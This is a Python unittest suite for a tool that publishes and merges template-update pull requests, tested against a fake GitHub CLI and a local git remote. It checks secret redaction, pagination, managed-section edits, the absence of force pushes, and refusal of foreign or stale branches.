"""tools/mercury_update.py (#688): publish, merge and verify against a fake `gh` and a fake git remote.

The remote is a local bare repository (so `git push` and `git fetch` are real); `gh` is a Python object that answers the
calls the tool makes and records them. Mercury is a throw-away repository whose `origin/master` ref is set by hand. The real
tools/mercury.py runs for `apply` and `check`. Nothing here touches the network."""
import contextlib
import hashlib
import importlib.util
import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
import unittest.mock
import urllib.parse
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "scripts" / "ci"))
from unittest_shard import load_tests  # noqa: E402,F401  CI runs one part per job (#806)
TOOL = ROOT / "tools" / "mercury_update.py"
REPO = "test/downstream"
BASE = "develop"
LOCK, CONFIG, V1_LOCK = ".mercury/lock.json", ".mercury/config.json", ".codex/mercury-template.lock"
DEV_ROLE = '---\ndescription: "Builds things."\nclaude:\n  model: sonnet\ncodex:\n  sandbox_mode: workspace-write\n---\n\n# Role: builder\n'
BOT = "mercury-update@users.noreply.github.com"
SECRET = "ghp_" + "A1b2C3d4" * 4


def load():
    spec = importlib.util.spec_from_file_location("mercury_update_tool", TOOL)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    spec.loader.exec_module(mod)
    return mod


U = load()


def write(path, data):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data if isinstance(data, bytes) else data.encode("utf-8"))


def git(repo, *args, check=True, email="dev@example.com"):
    r = subprocess.run(["git", "-C", str(repo), "-c", "user.name=dev", "-c", f"user.email={email}", *args],
                       capture_output=True, text=True, encoding="utf-8")
    if check:
        assert r.returncode == 0, r.stderr
    return r.stdout.strip()


def init(path, *flags):
    path.mkdir(parents=True, exist_ok=True)
    git(path, "init", "-q", *flags)
    git(path, "config", "core.autocrlf", "false")


class FakeGh:
    """The seam to GitHub. `prs` are open pull requests; heads are read live from the bare remote, as GitHub would."""

    def __init__(self, bare):
        self.bare, self.prs, self.calls = bare, [], []
        self.runs, self.statuses = {}, {}  # sha -> list
        self.total_override = {}
        self.next_number = 1
        self.fail_on = None
        self.on_comment = None  # called with the pull request after `gh pr comment`

    def sha(self, ref):
        r = subprocess.run(["git", "-C", str(self.bare), "rev-parse", "--verify", "--quiet", f"refs/heads/{ref}"],
                           capture_output=True, text=True)
        return r.stdout.strip() if r.returncode == 0 else "0" * 40  # a pull request whose branch is not in the remote

    def add_pr(self, ref, repo=REPO, **extra):
        pr = {"number": self.next_number, "ref": ref, "repo": repo, "state": "open", "draft": False, "mergeable": True,
              "base": BASE, "title": "t", **extra}
        self.next_number += 1
        self.prs.append(pr)
        return pr

    def item(self, pr):
        return {"number": pr["number"], "state": pr["state"], "draft": pr["draft"], "mergeable": pr["mergeable"],
                "mergeable_state": pr.get("mergeable_state", "clean"),
                "head": {"ref": pr["ref"], "sha": pr.get("sha") or self.sha(pr["ref"]),
                         "repo": None if pr["repo"] is None else {"full_name": pr["repo"]}},
                "base": {"ref": pr["base"]}}

    def set_checks(self, sha, checks):
        """checks: {name: (status, conclusion[, app slug])} as check runs; the app defaults to github-actions."""
        self.runs[sha] = [{"id": i, "name": n, "status": v[0], "conclusion": v[1], "app": {"slug": v[2] if len(v) > 2 else "github-actions"}}
                          for i, (n, v) in enumerate(checks.items(), 1)]

    def all_green(self, sha, names=("CI", "Mercury verify")):
        self.set_checks(sha, {n: ("completed", "success") for n in names})

    def api(self, path):
        base, _, query = path.partition("?")
        qs = urllib.parse.parse_qs(query)
        page, per = int(qs.get("page", ["1"])[0]), int(qs.get("per_page", ["100"])[0])
        window = slice((page - 1) * per, page * per)
        if base == f"repos/{REPO}/pulls":
            assert qs["state"] == ["open"] and qs["base"] == [BASE], qs
            return [self.item(p) for p in self.prs if p["state"] == "open"][window]
        if base.startswith(f"repos/{REPO}/pulls/"):
            number = int(base.rsplit("/", 1)[1])
            return self.item(next(p for p in self.prs if p["number"] == number))
        if base.startswith(f"repos/{REPO}/commits/") and base.endswith("/check-runs"):
            sha = base.split("/")[4]
            runs = self.runs.get(sha, [])
            return {"total_count": self.total_override.get(sha, len(runs)), "check_runs": runs[window]}
        if base.startswith(f"repos/{REPO}/commits/") and base.endswith("/statuses"):
            return self.statuses.get(base.split("/")[4], [])[window]
        raise AssertionError(f"unexpected gh api call: {path}")

    def __call__(self, args):
        self.calls.append(list(args))
        if self.fail_on and self.fail_on in args:
            raise U.Unsafe(f"command failed (exit 1): gh {' '.join(args[:3])}\nauthorization: token {SECRET}")
        if args[0] == "api":
            return json.dumps(self.api(args[1]))
        if args[:2] == ["pr", "create"]:
            opt = dict(zip(args[2::2], args[3::2]))
            pr = self.add_pr(opt["--head"], title=opt["--title"], body=Path(opt["--body-file"]).read_text(encoding="utf-8"))
            return f"https://github.com/{REPO}/pull/{pr['number']}\n"
        if args[:2] == ["pr", "edit"]:
            opt = dict(zip(args[3::2], args[4::2]))
            pr = next(p for p in self.prs if p["number"] == int(args[2]))
            pr["title"], pr["body"] = opt["--title"], Path(opt["--body-file"]).read_text(encoding="utf-8")
            return ""
        if args[:2] == ["pr", "comment"]:
            pr = next(p for p in self.prs if p["number"] == int(args[2]))
            pr.setdefault("comments", []).append(dict(zip(args[3::2], args[4::2]))["--body"])
            if self.on_comment:
                self.on_comment(pr)
            return ""
        if args[:2] == ["pr", "close"]:
            pr = next(p for p in self.prs if p["number"] == int(args[2]))
            pr["state"] = "closed"
            return ""
        if args[:2] == ["pr", "merge"]:
            pr = next(p for p in self.prs if p["number"] == int(args[2]))
            pr["state"] = "merged"
            return ""
        raise AssertionError(f"unexpected gh call: {args}")

    def named(self, *prefix):
        return [c for c in self.calls if c[:len(prefix)] == list(prefix)]


class Fixture(unittest.TestCase):
    """Mercury at c1 installed into `target` on `develop`; Mercury master can then move on."""
    install_first = True

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.m, self.bare, self.target = self.tmp / "mercury", self.tmp / "remote.git", self.tmp / "target"
        init(self.m)
        git(self.m, "remote", "add", "origin", "https://github.com/test/mercury.git")
        write(self.m / "mercury.json", json.dumps({"schema_version": 1, "packs": {
            "core": {"enabled": True, "required": True}, "extra": {"enabled": True}}}))
        write(self.m / "packs/core/pack.json", json.dumps({"schema_version": 1, "name": "core", "skills": {}}))
        write(self.m / "packs/core/claude.md", "@AGENTS.md\n")
        write(self.m / "packs/core/roles/dev.md", DEV_ROLE)
        write(self.m / "packs/extra/pack.json", json.dumps({"schema_version": 1, "name": "extra", "skills": {}}))
        self.c1 = self.m_commit(1)
        self.release(self.c1)
        init(self.bare, "--bare", "-b", BASE)
        init(self.target, "-b", BASE)
        git(self.target, "remote", "add", "origin", str(self.bare))
        write(self.target / CONFIG, json.dumps({"schema_version": 1, "packs": ["core", "extra"], "params": {
            "integration_branch": BASE, "required_checks": ["CI"]}}))
        write(self.target / "AGENTS.md", "# Project rules\n")
        write(self.target / "src/app.py", "print('app')\n")
        if self.install_first:
            self.mercury_tool("install", self.c1)
        else:
            self.seed_v1()
        git(self.target, "add", "-A")
        git(self.target, "commit", "-q", "-m", "base")
        git(self.target, "push", "-q", "origin", BASE)
        self.gh = FakeGh(self.bare)

    # --- Mercury ---

    def m_commit(self, n):
        write(self.m / "packs/core/agents.md", f"## Core\n\nCore text, version {n}.\n")
        write(self.m / "packs/extra/note.txt", f"note {n}\n")
        if n == 1:
            write(self.m / "packs/extra/old.txt", "old\n")  # shipped by c1 only: every later release deletes it downstream
        elif (self.m / "packs/extra/old.txt").exists():
            (self.m / "packs/extra/old.txt").unlink()
        git(self.m, "add", "-A")
        git(self.m, "commit", "-q", "-m", f"change {n}")
        return git(self.m, "rev-parse", "HEAD")

    def release(self, sha):
        git(self.m, "update-ref", "refs/remotes/origin/master", sha)

    def mercury_tool(self, mode, commit):
        r = subprocess.run([sys.executable, "-B", str(ROOT / "tools/mercury.py"), mode, "--source", str(self.m), "--target",
                            str(self.target), "--source-commit", commit], capture_output=True, text=True, encoding="utf-8")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def seed_v1(self):
        files = {".codex/agents/mercury-dev.toml": "# v1 toml\n", ".codex/project/mercury-readme.md": "v1 doc\n"}
        for rel, text in files.items():
            write(self.target / rel, text)
        write(self.target / V1_LOCK, json.dumps({"schema_version": 1, "files": {
            rel[len(".codex/"):]: hashlib.sha256(text.encode()).hexdigest() for rel, text in files.items()}}))

    def advance_base(self, commit):
        """The project merged an update to `commit` earlier (so the base lock names it)."""
        git(self.target, "switch", "-q", BASE)
        self.mercury_tool("apply", commit)
        git(self.target, "add", "-A")
        git(self.target, "commit", "-q", "-m", f"base at {commit[:7]}")
        git(self.target, "push", "-q", "origin", BASE)

    def reset_target(self):
        """A fresh job: the checkout is clean at the tip of the base branch."""
        git(self.target, "switch", "-q", "-f", BASE)
        git(self.target, "reset", "-q", "--hard", f"origin/{BASE}")

    # --- running the tool ---

    def run_tool(self, command, *extra, gh=None):
        args = [command, "--target", str(self.target), "--mercury", str(self.m), "--base", BASE, *extra]
        if command != "verify":
            args += ["--repo", REPO]
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            rc = U.main(args, gh=gh or self.gh)
        return rc, out.getvalue(), err.getvalue()

    def publish(self):
        return self.run_tool("publish")

    def merge(self, *extra):
        return self.run_tool("merge", *extra)

    def edit_branch(self, branch, edits, email="dev@example.com"):
        """Commit `edits` {path: text | callable(bytes) -> bytes | None to delete} on a branch of the remote, as someone else."""
        work = self.tmp / f"work-{len(list(self.tmp.glob('work-*')))}"
        git(self.tmp, "clone", "-q", "--branch", branch, str(self.bare), str(work))
        for rel, change in edits.items():
            p = work / rel
            if change is None:
                p.unlink()
            elif callable(change):
                write(p, change(p.read_bytes() if p.exists() else b""))
            else:
                write(p, change)
        git(work, "add", "-A", email=email)
        git(work, "commit", "-q", "-m", "edit", email=email)
        git(work, "push", "-q", "origin", f"HEAD:refs/heads/{branch}")
        return git(work, "rev-parse", "HEAD")

    def symlink_on_branch(self, branch, rel, target="elsewhere"):
        work = self.tmp / f"work-{len(list(self.tmp.glob('work-*')))}"
        git(self.tmp, "clone", "-q", "--branch", branch, str(self.bare), str(work))
        blob = subprocess.run(["git", "-C", str(work), "hash-object", "-w", "--stdin"], input=target, capture_output=True,
                              text=True, check=True).stdout.strip()
        git(work, "update-index", "--add", "--cacheinfo", f"120000,{blob},{rel}")
        git(work, "commit", "-q", "-m", "symlink")
        git(work, "push", "-q", "origin", f"HEAD:refs/heads/{branch}")
        return git(work, "rev-parse", "HEAD")

    def published(self, commit=None):
        """Move Mercury to a new released commit, publish it, and return (branch, head sha, pr)."""
        new = commit or self.m_commit(2)
        self.release(new)
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        pr = self.gh.prs[-1]
        self.reset_target()
        return pr["ref"], self.gh.sha(pr["ref"]), pr

    def remote_branches(self):
        return git(self.bare, "for-each-ref", "--format=%(refname:short)", "refs/heads/").split()


def new_lock_commit(text):
    return json.loads(text)["source_commit"]


class Diagnostics(unittest.TestCase):
    def test_redact_strips_tokens_userinfo_and_auth_headers(self):
        for text in (f"x {SECRET} y", "github_pat_" + "A" * 30, "https://user:pw@github.com/a/b.git", "Authorization: Bearer abc123",
                     "authorization: token abc"):
            with self.subTest(text=text):
                out = U.redact(text, 600)
                self.assertIn("<redacted>", out)
                for leaked in (SECRET, "A" * 30, "user:pw", "abc123", "abc"):
                    self.assertNotIn(leaked, out)

    def test_describe_cuts_arguments_only_after_redacting_them(self):
        shown = U.describe(["gh", "api", "x" * 70 + SECRET])
        self.assertNotIn(SECRET[:12], shown)
        self.assertNotIn("x-access-token", U.describe(["git", "push", "https://x-access-token:abc@github.com/a/b"]))

    def test_a_failing_command_reports_without_the_secret(self):
        code = f"import sys; sys.stderr.write('Authorization: token {SECRET}'); sys.exit(3)"
        with self.assertRaises(U.Unsafe) as cm:
            U.run([sys.executable, "-c", code])
        self.assertIn("exit 3", str(cm.exception))
        self.assertNotIn(SECRET, str(cm.exception))

    def test_an_unstartable_command_is_reported_by_type_only(self):
        with self.assertRaises(U.Unsafe) as cm:
            U.run(["definitely-not-a-command-xyz", SECRET])
        self.assertNotIn(SECRET, str(cm.exception))

    def test_main_never_prints_a_credential_from_gh(self):
        class Boom:
            def __call__(self, args):
                raise U.Unsafe(f"command failed: {U.redact('authorization: token ' + SECRET, 300)}")
        err = io.StringIO()
        with contextlib.redirect_stderr(err), contextlib.redirect_stdout(io.StringIO()):
            tmp = tempfile.TemporaryDirectory()
            self.addCleanup(tmp.cleanup)
            init(Path(tmp.name))
            rc = U.main(["merge", "--target", tmp.name, "--mercury", tmp.name, "--base", "main", "--repo", REPO], gh=Boom())
        self.assertEqual(rc, 2)
        self.assertNotIn(SECRET, err.getvalue())


class Pagination(unittest.TestCase):
    def setUp(self):
        self.saved = U.PER_PAGE, U.MAX_PAGES
        self.addCleanup(lambda: (setattr(U, "PER_PAGE", self.saved[0]), setattr(U, "MAX_PAGES", self.saved[1])))

    @staticmethod
    def lister(items, total=None, key=None):
        def gh(args):
            q = urllib.parse.parse_qs(args[1].partition("?")[2])
            page, per = int(q["page"][0]), int(q["per_page"][0])
            chunk = items[(page - 1) * per:page * per]
            return json.dumps({"total_count": len(items) if total is None else total, key: chunk} if key else chunk)
        return gh

    def test_every_page_is_read(self):
        U.PER_PAGE = 2
        self.assertEqual(U.paged(self.lister(list(range(5))), "x"), [0, 1, 2, 3, 4])
        self.assertEqual(U.paged(self.lister(list(range(5)), key="k"), "x?a=1", key="k"), [0, 1, 2, 3, 4])

    def test_running_out_of_pages_is_a_refusal(self):
        U.PER_PAGE, U.MAX_PAGES = 2, 2
        with self.assertRaises(U.Unsafe) as cm:
            U.paged(self.lister(list(range(5))), "x")
        self.assertIn("more than", str(cm.exception))
        with self.assertRaises(U.Unsafe):
            U.paged(self.lister(list(range(5)), key="k"), "x", key="k")

    def test_a_count_that_does_not_match_is_a_refusal(self):
        U.PER_PAGE = 2
        with self.assertRaises(U.Unsafe) as cm:
            U.paged(self.lister(list(range(3)), total=9, key="k"), "x", key="k")
        self.assertIn("read 3 of 9", str(cm.exception))

    def test_odd_answers_are_a_refusal(self):
        for answer in ('{"a": 1}', '"x"', "[1]"):
            with self.subTest(answer=answer), self.assertRaises(U.Unsafe):
                U.paged(lambda args, a=answer: a, "x", key="k")
        with self.assertRaises(U.Unsafe):
            U.paged(lambda args: '{"k": []}', "x", key="k")  # no total_count


class ManagedSection(unittest.TestCase):
    """entry_problem: only the bytes between the markers may change."""
    BEGIN = "<!-- MERCURY:BEGIN managed by tools/mercury.py -->"
    END = "<!-- MERCURY:END -->"

    def block(self, body, eol="\n"):
        return eol.join([self.BEGIN, body, self.END])

    def check(self, old, new, body="new"):
        h = U.inst.digest(self.block(body).encode())
        return U.entry_problem("AGENTS.md", None if old is None else old.encode(), None if new is None else new.encode(), {"AGENTS.md": h})

    def test_the_allowed_shapes(self):
        b = self.block("new")
        self.assertIsNone(self.check(None, b + "\n"))  # created
        self.assertIsNone(self.check("", b + "\n"))  # empty file
        self.assertIsNone(self.check("# mine\n", b + "\n\n# mine\n"))  # inserted at the top
        self.assertIsNone(self.check("# mine\r\n", self.block("new", "\r\n") + "\r\n\r\n# mine\r\n"))  # CRLF file
        self.assertIsNone(self.check("top\n" + self.block("old") + "\nbottom\n", "top\n" + b + "\nbottom\n"))  # updated in place

    def test_changes_outside_the_markers_are_refused(self):
        b = self.block("new")
        old = "top\n" + self.block("old") + "\nbottom\n"
        for new in ("TOP\n" + b + "\nbottom\n", "top\n" + b + "\nbottom!\n", "top\n" + b + "\n", b + "\nbottom\n"):
            with self.subTest(new=new):
                self.assertIn("outside the Mercury section", self.check(old, new))
        self.assertIn("outside", self.check("# mine\n", b + "\n\n# mine!\n"))
        self.assertIn("outside", self.check("# mine\n", "x\n" + b + "\n\n# mine\n"))
        self.assertIn("outside", self.check("# mine\n", b + "\n# mine\n"))  # the separator line is part of the contract

    def test_other_refusals(self):
        b = self.block("new")
        self.assertIn("deleted", self.check("x\n", None))
        self.assertIn("no Mercury section", self.check("x\n", "x\n"))
        self.assertIn("not the one recorded in the lock", self.check("# m\n", self.block("different") + "\n\n# m\n"))
        self.assertIn("markers", self.check("# m\n", b + "\n" + b + "\n\n# m\n"))
        self.assertIn("UTF-8", U.entry_problem("AGENTS.md", b"x", b"\xff\xfe", {}))

    def test_the_retired_claude_section_may_only_be_removed_the_way_apply_removes_it(self):
        old = self.block("old") + "\n\n# mine\n"
        recorded = {"CLAUDE.md": U.inst.digest(self.block("old").encode())}
        claude = lambda o, n: U.entry_problem("CLAUDE.md", o.encode(), None if n is None else n.encode(), {}, recorded)
        self.assertIsNone(claude(old, "@AGENTS.md\n\n# mine\n"))  # removed; the import takes the block's place
        self.assertIsNone(claude(self.block("old") + "\n@AGENTS.md\n", "@AGENTS.md\n"))  # the rest already imports it
        self.assertIn("other than by removing", claude(old, "\n# mine\n"))  # import missing
        self.assertIn("other than by removing", claude(old, "@AGENTS.md\n\n# mine!\n"))  # project bytes changed
        self.assertIn("other than by removing", claude("# mine\n", "@AGENTS.md\n# mine\n"))  # there was no section
        self.assertIn("deleted", claude(old, None))
        edited = self.block("edited") + "\n\n# mine\n"  # a block the old lock does not record (edited by hand)
        self.assertIn("not the one recorded in the old lock", claude(edited, "@AGENTS.md\n\n# mine\n"))
        # while the new lock still records a CLAUDE.md section (an older release), the ordinary rule applies
        h = U.inst.digest(self.block("new").encode())
        self.assertIn("no Mercury section", U.entry_problem("CLAUDE.md", old.encode(), b"@AGENTS.md\n\n# mine\n", {"CLAUDE.md": h}))


class Publish(Fixture):
    def test_publishes_a_branch_and_one_pull_request_for_the_released_commit(self):
        c2 = self.m_commit(2)
        self.release(c2)
        out_file = self.tmp / "gh_output.txt"
        with unittest.mock.patch.dict(os.environ, {"GITHUB_OUTPUT": str(out_file)}):
            rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        branch = f"mercury/update-{c2[:12]}"
        self.assertIn(branch, self.remote_branches())
        self.assertEqual(git(self.bare, "rev-parse", BASE), git(self.target, "rev-parse", f"origin/{BASE}"))  # base untouched
        create = self.gh.named("pr", "create")
        self.assertEqual(len(create), 1)
        opt = dict(zip(create[0][2::2], create[0][3::2]))
        self.assertEqual((opt["--repo"], opt["--base"], opt["--head"]), (REPO, BASE, branch))
        self.assertIn(c2[:12], opt["--title"])
        pr = self.gh.prs[0]
        for needle in (f"https://github.com/test/mercury/commit/{c2}", "Upstream changes since " + self.c1[:12], "change 2",
                       "`packs/", "`.mercury/lock.json`", "Do not push to this branch"):
            self.assertIn(needle.replace("`packs/", "`.mercury/packs/"), pr["body"], needle)
        self.assertEqual(out_file.read_text(), "published=true\n")
        # The commit is the tool's, carries the lock of c2, and the base..head diff is managed paths only.
        self.assertEqual(git(self.bare, "log", "-1", "--format=%ce", branch), BOT)
        lock = git(self.bare, "show", f"{branch}:{LOCK}")
        self.assertEqual(new_lock_commit(lock), c2)
        changed = git(self.bare, "diff", "--name-only", BASE, branch).split()
        self.assertNotIn("src/app.py", changed)
        self.assertNotIn(CONFIG, changed)
        self.assertIn("AGENTS.md", changed)

    def test_the_unreleased_tip_of_mercury_is_never_published(self):
        c2 = self.m_commit(2)
        self.release(c2)
        self.m_commit(3)  # on the Mercury checkout's HEAD, not on origin/master
        self.assertEqual(self.publish()[0], 0)
        self.assertEqual(new_lock_commit(git(self.bare, "show", f"mercury/update-{c2[:12]}:{LOCK}")), c2)

    def test_nothing_to_do_when_the_project_already_matches(self):
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        self.assertIn("nothing to do", out)
        self.assertEqual(self.gh.named("pr", "create"), [])
        self.assertEqual(self.remote_branches(), [BASE])

    def test_an_open_pull_request_for_the_same_commit_is_left_alone(self):
        branch, head, pr = self.published()
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        self.assertIn("already carries", out)
        self.assertEqual((self.gh.sha(branch), len(self.gh.named("pr", "create")), self.gh.named("pr", "edit")), (head, 1, []))

    def test_an_older_update_pull_request_gets_a_regular_push_on_top(self):
        branch, head, pr = self.published()
        c3 = self.m_commit(3)
        self.release(c3)
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        new_head = self.gh.sha(branch)
        self.assertNotEqual(new_head, head)
        self.assertEqual(git(self.bare, "merge-base", "--is-ancestor", head, new_head, check=False), "")  # a fast-forward
        self.assertEqual(subprocess.run(["git", "-C", str(self.bare), "merge-base", "--is-ancestor", head, new_head]).returncode, 0)
        self.assertEqual(len(self.gh.named("pr", "create")), 1)  # still one pull request
        self.assertEqual(len(self.gh.named("pr", "edit")), 1)
        self.assertIn(c3[:12], pr["title"])
        self.assertEqual(new_lock_commit(git(self.bare, "show", f"{branch}:{LOCK}")), c3)
        self.assertEqual(self.remote_branches(), [BASE, branch])  # no second branch
        self.assertEqual(git(self.bare, "log", "--format=%ce", f"{BASE}..{branch}").split(), [BOT, BOT])

    def test_a_ready_older_head_merges_before_a_new_release_can_replace_it(self):
        branch, head, pr = self.published()
        self.gh.all_green(head)
        self.release(self.m_commit(3))
        rc, out, err = self.run_tool("publish", "--required-checks-json", '["CI"]')
        self.assertEqual(rc, 0, out + err)
        self.assertEqual(self.gh.named("pr", "merge"), [
            ["pr", "merge", str(pr["number"]), "--repo", REPO, "--squash", "--match-head-commit", head]])
        self.assertEqual(self.gh.sha(branch), head)
        self.assertEqual(self.gh.named("pr", "edit"), [])

    def test_an_unstable_mergeable_state_is_accepted_when_required_checks_pass(self):
        branch, head, pr = self.published()
        self.release(self.m_commit(3))
        pr["mergeable_state"] = "unstable"
        commit_update = U.commit_update

        def finish_checks(*args):
            made = commit_update(*args)
            self.gh.set_checks(head, {"CI": ("completed", "success"), "Mercury verify": ("completed", "success"),
                                      "Optional check": ("completed", "failure")})
            return made

        with unittest.mock.patch.object(U, "commit_update", side_effect=finish_checks):
            rc, out, err = self.run_tool("publish", "--required-checks-json", '["CI"]')
        self.assertEqual(rc, 0, out + err)
        self.assertEqual(self.gh.named("pr", "merge"), [
            ["pr", "merge", str(pr["number"]), "--repo", REPO, "--squash", "--match-head-commit", head]])
        self.assertEqual(self.gh.sha(branch), head)
        self.assertEqual(self.gh.named("pr", "edit"), [])

    def test_a_required_check_restarting_after_preflight_allows_publication(self):
        branch, head, _ = self.published()
        self.gh.all_green(head)
        self.release(self.m_commit(3))
        api = self.gh.api

        def restart_after_read(path):
            result = api(path)
            if path.startswith(f"repos/{REPO}/commits/{head}/check-runs?"):
                self.gh.set_checks(head, {"CI": ("in_progress", None), "Mercury verify": ("completed", "success")})
            return result

        with unittest.mock.patch.object(self.gh, "api", side_effect=restart_after_read):
            rc, out, err = self.run_tool("publish", "--required-checks-json", '["CI"]')
        self.assertEqual(rc, 0, out + err)
        self.assertEqual(self.gh.named("pr", "merge"), [])
        self.assertNotEqual(self.gh.sha(branch), head)
        self.assertEqual(len(self.gh.named("pr", "edit")), 1)

    def test_a_green_but_nonmergeable_update_can_still_receive_a_new_release(self):
        branch, head, pr = self.published()
        for version, details in enumerate((
            {"draft": True, "mergeable": True, "mergeable_state": "draft"},
            {"draft": False, "mergeable": None, "mergeable_state": "unknown"},
            {"draft": False, "mergeable": True, "mergeable_state": "blocked"},
        ), 3):
            with self.subTest(details=details):
                pr.update(details)
                self.gh.all_green(head)
                self.release(self.m_commit(version))
                rc, out, err = self.run_tool("publish", "--required-checks-json", '["CI"]')
                self.assertEqual(rc, 0, out + err)
                new_head = self.gh.sha(branch)
                self.assertNotEqual(new_head, head)
                self.assertEqual(self.gh.named("pr", "merge"), [])
                head = new_head
                self.reset_target()

    def test_a_legacy_or_mismatched_publish_command_does_not_merge(self):
        branch, head, _ = self.published()
        self.gh.all_green(head)
        self.release(self.m_commit(3))
        rc, out, err = self.run_tool("publish", "--required-checks-json", "[]")
        self.assertEqual(rc, 2, out + err)
        self.assertEqual(self.gh.sha(branch), head)
        self.assertEqual(self.publish()[0], 0)
        self.assertNotEqual(self.gh.sha(branch), head)
        self.assertEqual(self.gh.named("pr", "merge"), [])

    def test_the_tool_has_no_force_push_anywhere(self):
        text = TOOL.read_text(encoding="utf-8")
        pushes = [l.strip() for l in text.splitlines() if '"push"' in l]
        self.assertEqual(len(pushes), 2, pushes)
        self.assertNotIn("force", pushes[0])
        self.assertNotIn('"+', pushes[0])
        # The other push only deletes a stale branch, conditional on its checked commit; it never updates a branch.
        self.assertEqual(pushes[1], 'git(target, "push", "origin", f"--force-with-lease=refs/heads/{branch}:{head}", '
                                    'f":refs/heads/{branch}")')
        self.assertEqual(text.count("--force-with-lease"), 2, "the docstring and the delete")
        self.assertEqual([l.strip() for l in text.splitlines() if "--force" in l and "--force-with-lease" not in l],
                         ['git(target, "worktree", "remove", "--force", str(tree))'])

    def test_a_branch_with_someone_elses_commit_is_never_built_on(self):
        branch, head, pr = self.published()
        theirs = self.edit_branch(branch, {"notes.txt": "mine\n"})
        c3 = self.m_commit(3)
        self.release(c3)
        self.reset_target()
        rc, out, err = self.publish()
        self.assertEqual(rc, 1, out + err)
        self.assertIn("did not make", err)
        self.assertEqual(self.gh.sha(branch), theirs)  # untouched
        self.assertEqual(self.gh.named("pr", "edit"), [])

    def test_a_remote_branch_without_an_open_pull_request_is_never_overwritten(self):
        c2 = self.m_commit(2)
        self.release(c2)
        git(self.target, "push", "-q", "origin", f"HEAD:refs/heads/mercury/update-{c2[:12]}")
        before = git(self.bare, "rev-parse", f"mercury/update-{c2[:12]}")
        rc, out, err = self.publish()
        self.assertEqual(rc, 1, out + err)
        self.assertIn("without an open pull request", err)
        self.assertEqual(git(self.bare, "rev-parse", f"mercury/update-{c2[:12]}"), before)

    def test_a_pull_request_that_is_ahead_of_master_is_not_touched(self):
        c2, c3 = self.m_commit(2), self.m_commit(3)
        self.release(c3)
        branch, head, pr = self.published(c3)
        self.release(c2)  # master was rewound (or the pull request came from somewhere else)
        rc, out, err = self.publish()
        self.assertEqual(rc, 1, out + err)
        self.assertIn("not an ancestor", err)
        self.assertEqual(self.gh.sha(branch), head)

    def test_a_dirty_or_stale_checkout_stops_before_anything_happens(self):
        self.release(self.m_commit(2))
        write(self.target / "stray.txt", "x")
        rc, out, err = self.publish()
        self.assertEqual((rc, "clean" in err), (1, True))
        (self.target / "stray.txt").unlink()
        write(self.target / "other.txt", "y")
        git(self.target, "add", "other.txt")
        git(self.target, "commit", "-q", "-m", "local only")
        rc, out, err = self.publish()
        self.assertEqual((rc, "tip of origin" in err), (1, True))
        self.assertEqual(self.remote_branches(), [BASE])
        self.assertEqual(self.gh.named("pr", "create"), [])

    def test_a_hand_edited_managed_file_stops_the_apply_and_pushes_nothing(self):
        self.release(self.m_commit(2))
        write(self.target / ".mercury/packs/extra/note.txt", "edited by hand\n")
        git(self.target, "add", "-A")
        git(self.target, "commit", "-q", "-m", "hand edit")
        git(self.target, "push", "-q", "origin", BASE)
        rc, out, err = self.publish()
        self.assertEqual(rc, 1, out + err)
        self.assertIn("modified by hand", err)
        self.assertEqual(self.remote_branches(), [BASE])

    def test_a_cross_repository_branch_or_a_second_update_pull_request_stops_publishing(self):
        self.release(self.m_commit(2))
        self.gh.add_pr("mercury/update-aaaaaaaaaaaa", repo="evil/fork")
        rc, out, err = self.publish()
        self.assertEqual((rc, "another repository" in err), (2, True))
        self.assertEqual(self.remote_branches(), [BASE])

    def test_publish_refuses_a_failure_of_gh_without_leaking_it(self):
        self.release(self.m_commit(2))
        self.gh.fail_on = "create"
        rc, out, err = self.publish()
        self.assertEqual(rc, 2)
        self.assertNotIn(SECRET, out + err)


class PublishStale(Fixture):
    """An update branch that no longer merges cleanly with the base, or whose update the base already has, is closed and
    deleted, and a fresh update is opened from the base (#746)."""

    def base_commit(self, edits):
        """The project commits on its base branch outside the update pull request."""
        git(self.target, "switch", "-q", BASE)
        for rel, text in edits.items():
            write(self.target / rel, text)
        git(self.target, "add", "-A")
        git(self.target, "commit", "-q", "-m", "project work")
        git(self.target, "push", "-q", "origin", BASE)
        self.reset_target()

    def test_a_branch_that_conflicts_with_a_hand_run_apply_on_the_base_is_rebuilt_from_the_base(self):
        c2, c3 = self.m_commit(2), self.m_commit(3)
        self.release(c3)
        branch, head, old_pr = self.published(c3)
        self.advance_base(c2)  # an agent ran `mercury.py apply` for c2 by hand: the same managed files, other content
        self.reset_target()
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        self.assertIn("conflicts with", out)
        self.assertEqual(old_pr["state"], "closed")
        self.assertIn("conflicts with", old_pr["comments"][0])
        new_pr = self.gh.prs[-1]
        self.assertNotEqual(new_pr["number"], old_pr["number"])
        self.assertEqual((new_pr["state"], new_pr["ref"]), ("open", branch))  # the same name, a new branch
        new_head = self.gh.sha(branch)
        self.assertNotEqual(new_head, head)
        self.assertEqual(git(self.bare, "merge-base", BASE, branch), git(self.bare, "rev-parse", BASE))  # cut from the base
        self.assertEqual(new_lock_commit(git(self.bare, "show", f"{branch}:{LOCK}")), c3)
        self.assertEqual(git(self.bare, "log", "--format=%ce", f"{BASE}..{branch}").split(), [BOT])
        self.assertEqual(subprocess.run(["git", "-C", str(self.bare), "merge-tree", "--write-tree", BASE, branch],
                                        capture_output=True).returncode, 0)

    def test_a_pull_request_whose_update_the_base_already_has_is_closed_and_nothing_is_opened(self):
        branch, head, pr = self.published()
        self.advance_base(new_lock_commit(git(self.bare, "show", f"{branch}:{LOCK}")))
        self.reset_target()
        rc, out, err = self.publish()
        self.assertEqual(rc, 0, out + err)
        self.assertIn("already matches", out)
        self.assertEqual(pr["state"], "closed")
